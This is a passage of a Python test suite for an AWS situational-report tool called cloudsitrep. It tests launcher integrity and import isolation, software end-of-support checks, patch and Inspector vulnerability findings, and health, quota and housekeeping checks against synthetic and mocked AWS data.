    assert "partition aws-us-gov, FIPS on" in out
    assert any("fips" in h or "us-gov" in h for h in tried)


def test_preflight_with_proxy_skips_direct_probe(monkeypatch, capsys):
    monkeypatch.setenv("HTTPS_PROXY", "http://proxy.example:3128")
    assert main(["preflight", "-s", "core"]) == 0
    assert "proxy" in capsys.readouterr().out.lower()


def _mini_bundle(tmp_path):
    """The launcher, the tool and a SHA256SUMS manifest, as make_bundle lays them out (no vendor)."""
    import hashlib
    import shutil
    root = Path(__file__).resolve().parent.parent
    dest = tmp_path / "cloudsitrep"
    shutil.copytree(root / "cloudsitrep", dest / "cloudsitrep", ignore=shutil.ignore_patterns("__pycache__"))
    for f in ("launch.py", "run.sh", "run.cmd"):
        shutil.copy2(root / f, dest / f)
    files = sorted(p for p in dest.rglob("*") if p.is_file())
    (dest / "SHA256SUMS").write_text("".join(
        f"{hashlib.sha256(p.read_bytes()).hexdigest()}  {p.relative_to(dest).as_posix()}\n" for p in files))
    return dest


def test_portable_launcher_verifies_and_isolates(tmp_path):
    import subprocess
    import sys
    dest = _mini_bundle(tmp_path)
    work = tmp_path / "work"
    work.mkdir()
    (work / "boto3.py").write_text("raise SystemExit('planted boto3 imported')\n")
    (work / "hashlib.py").write_text("raise SystemExit('planted hashlib imported')\n")
    env = {k: v for k, v in os.environ.items() if not k.startswith("PYTHON")}
    env["CLOUDSITREP_OUTPUT_ROOT"] = str(tmp_path / "out")

    def run(*args):
        return subprocess.run([sys.executable, "-I", "-B", "-X", "utf8", str(dest / "launch.py"), *args],
                              cwd=work, env=env, capture_output=True, text=True, timeout=120)
    r = run("verify")
    assert r.returncode == 0 and "integrity: OK" in r.stdout
    r = run("list")
    assert r.returncode == 0 and "ec2_instances" in r.stdout and "planted" not in r.stdout + r.stderr
    r = run("help")
    assert r.returncode == 0 and "preflight" in r.stdout and str(tmp_path / "out") in r.stdout
    assert not list(dest.rglob("__pycache__"))             # -B: nothing written into the bundle
    with open(dest / "cloudsitrep" / "cli.py", "a") as fh:
        fh.write("\n# changed\n")
    r = run("list")
    assert r.returncode == 5 and "modified: cloudsitrep/cli.py" in r.stderr


def test_portable_launcher_files():
    root = Path(__file__).resolve().parent.parent
    cmd = (root / "run.cmd").read_bytes()
    assert cmd.count(b"\n") == cmd.count(b"\r\n")           # cmd.exe needs CRLF
    assert b"\r" not in (root / "run.sh").read_bytes()
    text = cmd.decode()
    # %ERRORLEVEL% is expanded when a ( ) block is parsed, so the launch lines must not be in one
    for line in text.splitlines():
        if "launch.py" in line:
            assert not line.startswith((" ", "\t")) and "(" not in line.split("launch.py")[0]
    assert "launch.py" in (root / "run.sh").read_text()
    import importlib.util
    spec = importlib.util.spec_from_file_location("make_bundle", root / "tools" / "make_bundle.py")
    make_bundle = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(make_bundle)
    assert {"launch.py", "run.sh", "run.cmd"} <= set(make_bundle.COPY)


# ---- 0.12: lifecycle, patch runs, Inspector, health, connectivity, capacity, monitoring, housekeeping ----

def _synthetic(rows: dict, today="2026-12-15"):
    """A ScanResult built from rows (no AWS), as if every collector named in rows ran cleanly."""
    from datetime import datetime, timezone
    from cloudsitrep.runner import ScanResult
    load_all()
    now = datetime.fromisoformat(today).replace(hour=12, tzinfo=timezone.utc)
    for key, rs in rows.items():
        for r in rs:
            r.setdefault("Account", "123456789012")
            r.setdefault("Region", REGION)
    return ScanResult("123456789012", "aws", "arn:aws:iam::123456789012:user/x", [REGION], started=now,
                      finished=now, rows=rows, collectors=[COLLECTORS[k] for k in rows if k in COLLECTORS],
                      marking="COMPANY CONFIDENTIAL")


def _findings(res):
    from cloudsitrep.opschecks import run_ops_checks
    from cloudsitrep.tickets import enrich_findings
    found, results = run_ops_checks(res)
    enrich_findings(res, found)
    return found, {c.check: c for c in results}


def test_end_of_support_register_and_lifecycle_checks():
    from cloudsitrep.lifecycle import EXTENDED, PAST, SOON, SUPPORTED, support_rows
    res = _synthetic({
        "lambda_functions": [{"FunctionName": "old", "Runtime": "python3.9"},
                             {"FunctionName": "new", "Runtime": "python3.13"},
                             {"FunctionName": "img", "Runtime": "Image"}],
        "rds_engine_lifecycle": [
            {"Engine": "mysql", "MajorVersion": "5.7", "StandardSupportEnds": "2024-02-29",
             "ExtendedSupportEnds": "2027-02-28"},
            {"Engine": "aurora-postgresql", "MajorVersion": "14", "StandardSupportEnds": "2028-02-29",
             "ExtendedSupportEnds": "2031-02-28"}],
        "rds_instances": [{"DBInstanceIdentifier": "legacy", "Engine": "mysql", "EngineVersion": "5.7.44"},
                          {"DBInstanceIdentifier": "member", "Engine": "aurora-postgresql", "EngineVersion": "14.9",
                           "ClusterIdentifier": "c1"},
                          {"DBInstanceIdentifier": "sql", "Engine": "sqlserver-se", "EngineVersion": "15.0"}],
        "rds_clusters": [{"DBClusterIdentifier": "c1", "Engine": "aurora-postgresql", "EngineVersion": "14.9"}],
        "eks_versions": [{"KubernetesVersion": "1.29", "StandardSupportEnds": "2025-03-23",
                          "ExtendedSupportEnds": "2026-03-23"}],
        "eks_clusters": [{"ClusterName": "k", "Version": "1.29"}],
        "beanstalk_environments": [{"EnvironmentName": "web-prod", "Application": "web",
                                    "BranchLifecycle": "Retired", "Platform": "Python 3.8 AL2",
                                    "PlatformBranch": "Python 3.8 running on 64bit Amazon Linux 2",
                                    "ManagedUpdates": False, "Health": "Green"}],
        "elasticache_clusters": [{"CacheClusterId": "r-001", "ReplicationGroup": "r", "Engine": "redis",
                                  "EngineVersion": "5.0.6"},
                                 {"CacheClusterId": "r-002", "ReplicationGroup": "r", "Engine": "redis",
                                  "EngineVersion": "5.0.6"},
                                 {"CacheClusterId": "v", "Engine": "valkey", "EngineVersion": "8.0"}],
        "opensearch_domains": [{"DomainName": "logs", "EngineVersion": "OpenSearch_2.9"},
                               {"DomainName": "search", "EngineVersion": "OpenSearch_3.1"}],
    })
    sup = {(r["ResourceType"], r["Resource"]): r for r in support_rows(res)}
    assert sup[("Lambda Function", "old")]["Status"] == PAST
    assert sup[("Lambda Function", "new")]["Status"] == SUPPORTED
    assert ("Lambda Function", "img") not in sup                       # container images: no runtime date
    assert sup[("RDS Instance", "legacy")]["Status"] == EXTENDED       # RDS Extended Support charges
    assert sup[("RDS Cluster", "c1")]["Status"] == SUPPORTED and ("RDS Instance", "member") not in sup
    assert ("RDS Instance", "sql") not in sup                          # commercial engines: vendor lifecycle
    assert sup[("EKS Cluster", "k")]["Status"] == PAST
    assert sup[("Beanstalk Environment", "web-prod")]["Status"] == PAST
    assert sup[("ElastiCache Cluster", "r")]["Status"] == EXTENDED     # one row per replication group
    assert sum(k[0] == "ElastiCache Cluster" for k in sup) == 1
    assert sup[("OpenSearch Domain", "logs")]["Status"] == EXTENDED
    assert sup[("OpenSearch Domain", "search")]["Status"] == SUPPORTED
    assert list(support_rows(res))[0]["Status"] == PAST                # worst first

    found, checks = _findings(res)
    by = {(f.check, f.resource): f for f in found}
    assert by[("Lambda runtime deprecated or ending soon", "old")].severity == "High"
    assert by[("Database engine past standard support (Extended Support charges)", "legacy")].severity == "High"
    assert ("Database engine past standard support (Extended Support charges)", "c1") not in by
    assert by[("Elastic Beanstalk platform branch deprecated or retired", "web-prod")]
    eb = by[("Elastic Beanstalk environment without managed platform updates", "web-prod")]
    assert "ManagedActionsEnabled,Value=true" in eb.fix
    # within 180 days: Medium
    soon = _synthetic({"lambda_functions": [{"FunctionName": "n", "Runtime": "nodejs22.x"}]}, today="2027-01-15")
    f, _ = _findings(soon)
    assert [x.severity for x in f if x.check.startswith("Lambda runtime")] == ["Medium"]
    assert SOON.startswith("Ends within")


def test_patch_runs_windows_and_replaced_instances():
    res = _synthetic({
        "ec2_instances": [
            {"InstanceId": "i-solo", "Name": "solo", "State": "running", "_tags": {}},
            {"InstanceId": "i-asg1", "Name": "a1", "State": "running", "_tags": {"aws:autoscaling:groupName": "web"}},
            {"InstanceId": "i-asg2", "Name": "a2", "State": "running", "_tags": {"aws:autoscaling:groupName": "web"}},
            {"InstanceId": "i-eb", "Name": "e", "State": "running",
             "_tags": {"elasticbeanstalk:environment-name": "api-prod", "aws:autoscaling:groupName": "awseb-x"}}],
        "patch_compliance": [
            {"InstanceId": i, "InstanceName": i, "PatchStatus": "x", "MissingCount": 3, "FailedCount": 0,
             "CriticalMissing": 1, "SecurityMissing": 0, "InstalledPendingReboot": 0, "InstalledRejected": 0,
             "OtherNonCompliant": 0, "LastOperationEnd": "2026-12-14T00:00:00Z", "LastOperation": "Scan"}
            for i in ("i-solo", "i-asg1", "i-asg2", "i-eb")],
        "patch_runs": [
            {"InstanceId": "i-solo", "LastFailure": "2026-12-14T03:00:00Z", "LastFailureStatus": "Failed",
             "LastFailureOperation": "Install", "LastFailureDetail": "Failed", "LastFailureCommandId": "c-1",
             "Failed30d": 2, "AssociationStatus": "NON_COMPLIANT", "AssociationsFailing": 1,
             "AssociationLastRun": "2026-12-14T03:00:00Z"},
            {"InstanceId": "i-asg1", "LastFailure": "2026-12-10T03:00:00Z", "LastFailureStatus": "TimedOut",
             "LastFailureOperation": "Scan", "LastFailureCommandId": "c-0", "Failed30d": 1,
             "AssociationStatus": "COMPLIANT"}],
        "maintenance_window_runs": [
            {"WindowId": "mw-1", "Name": "patch-sun", "Enabled": True, "Schedule": "cron(0 3 ? * SUN *)",
             "Runs35d": 5, "Failed35d": 1, "LastRunStatus": "FAILED", "LastRunStart": "2026-12-13T03:00:00Z",
             "LastRunDetail": "One or more tasks failed", "LastRunExecutionId": "e-1", "LastSuccess": None},
            {"WindowId": "mw-2", "Name": "never", "Enabled": True, "Schedule": "cron(0 3 ? * SUN#5 *)",
             "Runs35d": 0, "LastRunStatus": ""},
            {"WindowId": "mw-3", "Name": "ok", "Enabled": True, "Schedule": "rate(7 days)", "Runs35d": 5,
             "LastRunStatus": "SUCCESS"}],
    })
    found, checks = _findings(res)
    by = {(f.check, f.resource): f for f in found}
    failed = by[("Last patch run failed", "i-solo")]
    assert failed.severity == "High" and "c-1" in failed.action and "2 failed run(s)" in failed.detail
    # i-asg1 failed on the 10th but Patch Manager recorded a successful operation on the 14th: resolved
    assert ("Last patch run failed", "i-asg1") not in by
    assert ("State Manager association failing", "i-solo") in by
    assert by[("Maintenance window's last run failed", "mw-1")].severity == "High"
    assert ("Enabled maintenance window hasn't run in 35 days", "mw-2") in by
    assert ("Enabled maintenance window hasn't run in 35 days", "mw-3") not in by
    # Auto Scaling / Beanstalk instances: fix the image or platform, not the instance
    crit = {f.resource: f for f in found if f.check == "Missing critical or security patches"}
    assert crit["i-solo"].fix.startswith("aws ssm send-command") and not crit["i-solo"].replaced_by
    assert crit["i-asg1"].replaced_by == "asg:web" and "instance refresh" in crit["i-asg1"].action
    assert "start-instance-refresh --auto-scaling-group-name web" in crit["i-asg1"].fix
    assert crit["i-eb"].replaced_by == "eb:api-prod" and "update-environment" in crit["i-eb"].fix
    from cloudsitrep.tickets import fix_command_rows
    rows = [r for r in fix_command_rows(found) if r["Check"] == "Missing critical or security patches"]
    cmds = "\n".join(r["Command"] for r in rows)
    assert cmds.count("start-instance-refresh --auto-scaling-group-name web") == 1   # one per group
    install = next(r for r in rows if "send-command" in r["Command"])
    assert install["ResourceIds"] == "i-solo"                         # replaced instances left out of the batch


def test_inspector_cross_check_and_kev(monkeypatch):
    from cloudsitrep import kev
    monkeypatch.setattr(kev, "catalog", lambda: {"CVE-2024-6387": {"dueDate": "2025-01-01",
                                                                   "knownRansomwareCampaignUse": "Known"}})
    res = _synthetic({
        "ec2_instances": [{"InstanceId": "i-1", "Name": "web", "State": "running", "_tags": {}},
                          {"InstanceId": "i-2", "Name": "db", "State": "running", "_tags": {}},
                          {"InstanceId": "i-3", "Name": "dark", "State": "running", "_tags": {}}],
        "patch_compliance": [
            {"InstanceId": i, "InstanceName": i, "MissingCount": 0, "FailedCount": 0, "CriticalMissing": 0,
             "SecurityMissing": 0, "InstalledPendingReboot": 0, "InstalledRejected": 0, "OtherNonCompliant": 0,
             "LastOperationEnd": "2026-12-14T00:00:00Z", "LastOperation": "Scan"} for i in ("i-1", "i-2")],
        "inspector": [
            {"ResourceType": "EC2 Instance", "ResourceId": "i-1", "ScanStatus": "ACTIVE", "ScanReason": "SUCCESSFUL",
             "Critical": 1, "High": 2, "FixAvailable": 3, "CriticalHighCVEs": "CVE-2024-6387, CVE-2025-1",
             "_cve_list": ["CVE-2024-6387", "CVE-2025-1"]},
            {"ResourceType": "EC2 Instance", "ResourceId": "i-2", "ScanStatus": "INACTIVE",
             "ScanReason": "UNMANAGED_EC2_INSTANCE", "Critical": 0, "High": 0, "FixAvailable": 0,
             "CriticalHighCVEs": "", "_cve_list": []},
            {"ResourceType": "Lambda Function", "ResourceId": "fn", "Critical": 2, "High": 0, "FixAvailable": 2,
             "CriticalHighCVEs": "CVE-2025-2", "_cve_list": ["CVE-2025-2"]}],
    })
    found, checks = _findings(res)
    by = {(f.check, f.resource): f for f in found}
    cross = by[("Inspector finds critical/high CVEs that Patch Manager calls compliant", "i-1")]
    assert cross.severity == "High" and "baseline" in cross.action
    k = by[("Inspector: known-exploited CVE (CISA KEV) present", "i-1")]
    assert "CVE-2024-6387" in k.detail and "ransomware" in k.detail
    assert ("Lambda function or container image with critical vulnerabilities", "fn") in by
    assert ("Running instance not scanned by Inspector", "i-2") in by     # unmanaged
    assert ("Running instance not scanned by Inspector", "i-3") in by     # not covered at all
    assert ("Running instance not scanned by Inspector", "i-1") not in by


def test_health_connectivity_capacity_monitoring_housekeeping():
    res = _synthetic({
        "ec2_instances": [{"InstanceId": "i-r", "Name": "r", "State": "running", "_tags": {}}],
        "ec2_health": [{"InstanceId": "i-r", "SystemStatus": "impaired", "InstanceStatus": "ok", "EbsStatus": "ok",
                        "ImpairedSince": "2026-12-14T00:00:00Z", "NextEvent": "instance-retirement",
                        "NextEventStart": "2026-12-20T00:00:00Z", "NextEventDescription": "hardware degraded"}],
        "vpn_connections": [{"VpnConnectionId": "vpn-1", "State": "available", "TunnelsUp": 1, "Tunnels": 2,
                             "TunnelDetail": "1.2.3.4 UP, 5.6.7.8 DOWN"},
                            {"VpnConnectionId": "vpn-2", "State": "available", "TunnelsUp": 0, "Tunnels": 2,
                             "TunnelDetail": "down"}],
        "direct_connect": [{"Kind": "Connection", "Id": "dxcon-1", "State": "down", "Location": "EqDC2"}],
        "pending_maintenance": [{"Service": "RDS", "Resource": "db1", "Action": "system-update",
                                 "AppliesBy": "2026-12-25T00:00:00Z", "Status": "not scheduled",
                                 "_arn": "arn:aws:rds:us-east-1:123456789012:db:db1"},
                                {"Service": "ElastiCache", "Resource": "r", "Action": "elc-2026-01",
                                 "Severity": "critical", "AppliesBy": "2027-01-10T00:00:00Z", "Status": "not-applied"}],
        "opensearch_domains": [{"DomainName": "s", "EngineVersion": "OpenSearch_2.19", "SoftwareUpdate": "available",
                                "SoftwareNewVersion": "R2026", "SoftwareAutoUpdateDate": "2026-12-30T00:00:00Z"}],
        "kms_keys": [{"KeyId": "k1", "State": "PendingDeletion", "DeletionDate": "2026-12-22T00:00:00Z"}],
        "vpcs": [{"VpcId": "vpc-1", "FlowLogsEnabled": False}, {"VpcId": "vpc-2", "FlowLogsEnabled": True}],
        "subnets": [{"SubnetId": "subnet-full", "CidrBlock": "10.0.0.0/24", "AvailableIps": 3},
                    {"SubnetId": "subnet-ok", "CidrBlock": "10.0.1.0/24", "AvailableIps": 200}],
        "network_interfaces": [{"NetworkInterfaceId": "eni-free", "Status": "available", "RequesterManaged": False,
                                "InterfaceType": "interface", "SecurityGroups": "sg-used"},
                               {"NetworkInterfaceId": "eni-in", "Status": "in-use", "InterfaceType": "interface",
                                "SecurityGroups": "sg-used"}],
        "elastic_ips": [{"PublicIp": "1.1.1.1"}] * 5,
        "service_quotas": [
            {"Service": "ec2", "QuotaCode": "L-1216C47A", "QuotaName": "Running On-Demand Standard", "Value": 100,
             "Usage": 97, "Adjustable": True, "_counted": ""},
            {"Service": "ec2", "QuotaCode": "L-0263D0A3", "QuotaName": "EC2-VPC Elastic IPs", "Value": 5,
             "Usage": None, "Adjustable": True, "_counted": "elastic_ips"}],
        "security_group_rules": [{"GroupId": "sg-used", "GroupName": "app", "Source": "0.0.0.0/0"},
                                 {"GroupId": "sg-orphan", "GroupName": "old", "Source": "10.0.0.0/8"},
                                 {"GroupId": "sg-ref", "GroupName": "db", "Source": "10.0.0.0/8"},
                                 {"GroupId": "sg-used", "GroupName": "app", "Source": "sg-ref"},
                                 {"GroupId": "sg-default", "GroupName": "default", "Source": ""}],
        "account_monitoring": [{"Region": REGION, "CloudTrailLogging": False, "ConfigRecording": False,
                                "ConfigLastStatus": "Failure", "GuardDuty": "ENABLED", "GuardDutyHighFindings": 2}],
        "log_groups": [{"LogGroupName": "/big", "RetentionDays": "Never expire", "StoredGB": 40},
                       {"LogGroupName": "/small", "RetentionDays": "Never expire", "StoredGB": 0.1}],
        "reservations": [{"Kind": "EC2 Reserved Instance", "Id": "ri-1", "Type": "m5.large",
                          "End": "2027-01-20T00:00:00Z"},
                         {"Kind": "EC2 Reserved Instance", "Id": "ri-2", "Type": "m5.large",
                          "End": "2028-01-20T00:00:00Z"}],
    })
    found, checks = _findings(res)
    by = {(f.check, f.resource): f for f in found}
    assert by[("EC2 scheduled event (retirement, reboot, maintenance)", "i-r")].severity == "High"
    assert "system" in by[("EC2 status check failing", "i-r")].detail
    assert by[("VPN tunnel down", "vpn-1")].severity == "Medium" and by[("VPN tunnel down", "vpn-2")].severity == "High"
    assert ("Direct Connect connection or virtual interface down", "dxcon-1") in by
    rds = by[("Pending database maintenance", "db1")]
    assert rds.severity == "Medium" and "apply-pending-maintenance-action" in rds.action
    assert by[("Pending database maintenance", "r")].severity == "High"
    assert by[("OpenSearch service software update available", "s")].severity == "Medium"
    assert by[("KMS key scheduled for deletion", "k1")].fix.startswith("aws kms cancel-key-deletion")
    assert ("VPC without flow logs", "vpc-1") in by and ("VPC without flow logs", "vpc-2") not in by
    assert "create-flow-logs" in by[("VPC without flow logs", "vpc-1")].fix
    assert by[("Subnet running out of IP addresses", "subnet-full")].severity == "Medium"
    assert ("Subnet running out of IP addresses", "subnet-ok") not in by
    assert by[("Service quota nearly used", "L-1216C47A")].severity == "High"
    eip = by[("Service quota nearly used", "L-0263D0A3")]                     # 5 of 5, counted
    assert eip.severity == "High" and "5 of 5" in eip.detail
    assert by[("CloudTrail not logging in region", REGION)].severity == "High"
    assert ("AWS Config not recording", REGION) in by
    assert "2 high-severity" in by[("GuardDuty off or holding high-severity findings", REGION)].detail
    assert "put-retention-policy" in by[("Log group never expires (1 GB or more)", "/big")].fix
    assert ("Log group never expires (1 GB or more)", "/small") not in by
    assert ("Reservation or Savings Plan ends within 60 days", "ri-1") in by
    assert ("Reservation or Savings Plan ends within 60 days", "ri-2") not in by
    assert ("Unattached network interface", "eni-free") in by and ("Unattached network interface", "eni-in") not in by
    unused = {f.resource for f in found if f.check == "Security group not used"}
    assert unused == {"sg-orphan"}                       # sg-used on an ENI, sg-ref referenced, default skipped
    assert all(c.not_checked == "" for c in checks.values())


@mock_aws
def test_new_collectors_parse_aws_responses(monkeypatch):
    """The new collectors against moto plus canned answers for the calls moto lacks."""
    from datetime import datetime, timezone
    t = datetime(2026, 12, 14, 3, tzinfo=timezone.utc)
    seed()
    iid = boto3.client("ec2", region_name=REGION).describe_instances()["Reservations"][0]["Instances"][0]["InstanceId"]
    monkeypatch.setitem(AWS_FAKES, "ListCommands", lambda p: {"Commands": [
        {"CommandId": "c-ok", "Parameters": {"Operation": ["Install"]}, "Status": "Success", "ErrorCount": 0,
         "DeliveryTimedOutCount": 0, "RequestedDateTime": t.replace(day=7)},
        {"CommandId": "c-bad", "Parameters": {"Operation": ["Install"]}, "Status": "Failed", "ErrorCount": 1,
         "DeliveryTimedOutCount": 0, "RequestedDateTime": t}]}
        if p["Filters"][0]["value"] == "AWS-RunPatchBaseline" else {"Commands": []})
    seen_filters = []

    def invocations(p):
        seen_filters.append(p)
        assert "Filters" not in p and p.get("CommandId")           # direct lookups only, never a history scan
        every = {"c-ok": [{"CommandId": "c-ok", "InstanceId": iid, "Status": "Success",
                           "RequestedDateTime": t.replace(day=7)}],
                 "c-bad": [{"CommandId": "c-bad", "InstanceId": iid, "Status": "Failed", "StatusDetails": "Failed",
                            "RequestedDateTime": t}]}
        return {"CommandInvocations": every[p["CommandId"]]}
    monkeypatch.setitem(AWS_FAKES, "ListCommandInvocations", invocations)
    monkeypatch.setitem(AWS_FAKES, "BatchGetAccountStatus", {"accounts": [{"accountId": "123456789012",
        "state": {"status": "ENABLED"}, "resourceState": {"ec2": {"status": "ENABLED"},
                                                          "ecr": {"status": "DISABLED"}, "lambda": {"status": "ENABLED"}}}]})
    monkeypatch.setitem(AWS_FAKES, "ListCoverage", {"coveredResources": [
        {"resourceId": iid, "resourceType": "AWS_EC2_INSTANCE", "accountId": "123456789012", "scanType": "PACKAGE",
         "scanStatus": {"statusCode": "ACTIVE", "reason": "SUCCESSFUL"}, "scanMode": "EC2_SSM_AGENT_BASED"}]})
    monkeypatch.setitem(AWS_FAKES, "ListFindingAggregations", lambda p: {"aggregationType": p["aggregationType"],
        "responses": [{"ec2InstanceAggregation": {"instanceId": iid, "severityCounts": {"critical": 1, "high": 1}}}]
        if p["aggregationType"] == "AWS_EC2_INSTANCE" else []})
    monkeypatch.setitem(AWS_FAKES, "ListFindings", {"findings": [
        {"findingArn": "a", "awsAccountId": "123456789012", "type": "PACKAGE_VULNERABILITY", "description": "d",
         "severity": "CRITICAL", "status": "ACTIVE", "firstObservedAt": t, "lastObservedAt": t, "fixAvailable": "YES",
         "packageVulnerabilityDetails": {"vulnerabilityId": "CVE-2024-6387", "source": "NVD", "vulnerablePackages": []},
         "resources": [{"type": "AWS_EC2_INSTANCE", "id": iid}], "remediation": {}}]})
    monkeypatch.setitem(AWS_FAKES, "ListServiceQuotas", lambda p: {"Quotas": [
        {"ServiceCode": "ec2", "QuotaCode": "L-1216C47A", "QuotaName": "Running On-Demand Standard", "Value": 64.0,
         "Adjustable": True, "UsageMetric": {"MetricNamespace": "AWS/Usage", "MetricName": "ResourceCount",
                                             "MetricDimensions": {"Resource": "vCPU", "Service": "EC2",
                                                                  "Type": "Resource", "Class": "Standard/OnDemand"},
                                             "MetricStatisticRecommendation": "Maximum"}},
        {"ServiceCode": "ec2", "QuotaCode": "L-NOUSE", "QuotaName": "x", "Value": 5.0}] if p["ServiceCode"] == "ec2"
        else [{"ServiceCode": "vpc", "QuotaCode": "L-F678F1CE", "QuotaName": "VPCs per Region", "Value": 5.0}]})
    monkeypatch.setitem(AWS_FAKES, "GetMetricData", lambda p: {"MetricDataResults": [
        {"Id": q["Id"], "Label": "", "Values": [40.0, 52.0], "Timestamps": [t, t], "StatusCode": "Complete"}
        for q in p["MetricDataQueries"]]})
    monkeypatch.setitem(AWS_FAKES, "DescribeDBMajorEngineVersions", lambda p: {"DBMajorEngineVersions": [
        {"Engine": p["Engine"], "MajorEngineVersion": "8.0", "SupportedEngineLifecycles": [
            {"LifecycleSupportName": "open-source-rds-standard-support", "LifecycleSupportStartDate": t,
             "LifecycleSupportEndDate": datetime(2026, 7, 31, tzinfo=timezone.utc)},
            {"LifecycleSupportName": "open-source-rds-extended-support", "LifecycleSupportStartDate": t,
             "LifecycleSupportEndDate": datetime(2029, 7, 31, tzinfo=timezone.utc)}]}] if p["Engine"] == "mysql" else []})
    monkeypatch.setitem(AWS_FAKES, "DescribeClusterVersions", {"clusterVersions": [
        {"clusterVersion": "1.30", "versionStatus": "EXTENDED_SUPPORT", "endOfStandardSupportDate": t,
         "endOfExtendedSupportDate": datetime(2027, 7, 23, tzinfo=timezone.utc)}]})
    monkeypatch.setitem(AWS_FAKES, "DescribeEnvironments", {"Environments": [
        {"EnvironmentName": "web-prod", "EnvironmentId": "e-1", "ApplicationName": "web", "Status": "Ready",
         "Health": "Yellow", "HealthStatus": "Warning", "PlatformArn":
         "arn:aws:elasticbeanstalk:us-east-1::platform/Python 3.8 running on 64bit Amazon Linux 2/3.5.0"}]})
    monkeypatch.setitem(AWS_FAKES, "DescribePlatformVersion", {"PlatformDescription": {
        "PlatformBranchName": "Python 3.8 running on 64bit Amazon Linux 2", "PlatformBranchLifecycleState": "Retired",
        "PlatformVersion": "3.5.0", "OperatingSystemName": "Amazon Linux", "OperatingSystemVersion": "2"}})
    monkeypatch.setitem(AWS_FAKES, "DescribeConfigurationSettings", {"ConfigurationSettings": [{"OptionSettings": [
        {"Namespace": "aws:elasticbeanstalk:managedactions", "OptionName": "ManagedActionsEnabled", "Value": "false"}]}]})
    monkeypatch.setitem(AWS_FAKES, "DescribeEnvironmentManagedActions", {"ManagedActions": []})
    monkeypatch.setitem(AWS_FAKES, "DescribeVpnConnections", {"VpnConnections": [
        {"VpnConnectionId": "vpn-1", "State": "available", "Type": "ipsec.1", "CustomerGatewayId": "cgw-1",
         "VgwTelemetry": [{"OutsideIpAddress": "1.2.3.4", "Status": "UP"},
                          {"OutsideIpAddress": "5.6.7.8", "Status": "DOWN", "StatusMessage": "IPSEC IS DOWN"}]}]})
    monkeypatch.setitem(AWS_FAKES, "DescribeInstanceStatus", {"InstanceStatuses": [
        {"InstanceId": iid, "InstanceState": {"Code": 16, "Name": "running"},
         "SystemStatus": {"Status": "ok"}, "InstanceStatus": {"Status": "ok"},
         "Events": [{"Code": "system-reboot", "Description": "scheduled reboot", "NotBefore": t.replace(day=20)},
                    {"Code": "instance-stop", "Description": "[Completed] old", "NotBefore": t.replace(day=1)}]}]})
    monkeypatch.setitem(AWS_FAKES, "GetFindingsStatistics", {"FindingStatistics": {"CountBySeverity": {"8.0": 3, "5.0": 1}}})
    keys = ["patch_runs", "inspector", "service_quotas", "rds_engine_lifecycle", "eks_versions",
            "beanstalk_environments", "vpn_connections", "ec2_health", "account_monitoring", "kms_keys", "log_groups",
            "network_interfaces", "maintenance_window_runs", "pending_maintenance", "direct_connect", "reservations"]
    res = run_scan(AwsContext(), select(keys), [REGION], quiet=True)
    assert not [e for e in res.errors if e["Severity"] != "info"], res.errors
    R = res.rows
    pr = R["patch_runs"][0]
    assert pr["LastFailureStatus"] == "Failed" and pr["LastFailureOperation"] == "Install" and pr["Failed30d"] == 1
    assert [f["CommandId"] for f in seen_filters] == ["c-bad"]     # only the run that had errors is opened
    ins = R["inspector"][0]
    assert (ins["ResourceId"], ins["Critical"], ins["High"], ins["FixAvailable"]) == (iid, 1, 1, 1)
    assert ins["CriticalHighCVEs"] == "CVE-2024-6387"
    q = {r["QuotaCode"]: r for r in R["service_quotas"]}
    assert q["L-1216C47A"]["Usage"] == 52.0 and q["L-1216C47A"]["UsagePct"] == 81.2
    assert "L-NOUSE" not in q and q["L-F678F1CE"]["_counted"] == "vpcs"
    assert R["rds_engine_lifecycle"][0]["MajorVersion"] == "8.0"
    assert R["eks_versions"][0]["Status"] == "EXTENDED_SUPPORT"
    eb = R["beanstalk_environments"][0]
    assert (eb["BranchLifecycle"], eb["ManagedUpdates"], eb["Health"]) == ("Retired", False, "Yellow")
    vpn = R["vpn_connections"][0]
    assert (vpn["TunnelsUp"], vpn["Tunnels"]) == (1, 2) and "IPSEC IS DOWN" in vpn["TunnelDetail"]
    h = R["ec2_health"][0]
    assert h["NextEvent"] == "system-reboot" and h["ScheduledEvents"] == "system-reboot"   # [Completed] dropped
    mon = R["account_monitoring"][0]
    assert mon["CloudTrailLogging"] is False and "ENABLED (EC2, LAMBDA)" == mon["Inspector"]
    found, _ = _findings(res)
    checks = {f.check for f in found}
    assert {"Last patch run failed", "Elastic Beanstalk platform branch deprecated or retired",
            "VPN tunnel down", "Service quota nearly used", "CloudTrail not logging in region"} <= checks
    assert "inspector2:ListFindings" in json.dumps(iam_policy(["all"]))


@mock_aws
def test_inspector_off_is_a_status_not_an_error(monkeypatch):
    monkeypatch.setitem(AWS_FAKES, "BatchGetAccountStatus", {"accounts": [{"accountId": "123456789012",
                                                                           "state": {"status": "DISABLED"}}]})
    res = run_scan(AwsContext(), select(["inspector", "account_monitoring"]), [REGION], quiet=True)
    assert res.rows["inspector"] == [] and not res.errors
    assert res.rows["account_monitoring"][0]["Inspector"] == "DISABLED"


def test_end_of_support_sheet_in_report(tmp_path):
    from cloudsitrep.output import write_all
    res = _synthetic({"lambda_functions": [{"FunctionName": "old", "Runtime": "python3.8"}],
                      "ec2_instances": [{"InstanceId": "i-1", "Name": "a", "State": "running", "_tags": {},
                                         "OS": "Windows Server 2012 R2",
                                         "OSSupport": "Past end of support (2023-10-10)"}]})
    paths = write_all(res, tmp_path, ["xlsx", "json"], "T")
    wb = load_workbook(next(p for p in paths if p.suffix == ".xlsx"))
    assert "End of Support" in wb.sheetnames
    ws = wb["End of Support"]
    vals = [c.value for row in ws.iter_rows() for c in row]
    assert "python3.8" in vals and "Windows Server 2012 R2" in vals
    js = json.loads(next(p for p in paths if p.suffix == ".json").read_text())
    assert "End of Support" in json.dumps(js)


def test_probe_rides_out_a_throttled_resolver(monkeypatch):
    """CloudShell/VPC resolvers throttle bursts of lookups ('Temporary failure in name resolution').
    That must never become a false 'no network route'; only definite answers do."""
    import socket
    import threading
    import time as _time
    from cloudsitrep import session as sess
    monkeypatch.setattr(sess.time, "sleep", lambda s: None)
    calls = {}

    class Conn:
        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False

    def fake(addr, timeout=None):
        host = addr[0]
        calls[host] = calls.get(host, 0) + 1
        if host.startswith("flaky") and calls[host] < 3:
            raise socket.gaierror(socket.EAI_AGAIN, "Temporary failure in name resolution")
        if host.startswith("busy"):
            raise socket.gaierror(socket.EAI_AGAIN, "Temporary failure in name resolution")
        if host.startswith("nxdomain"):
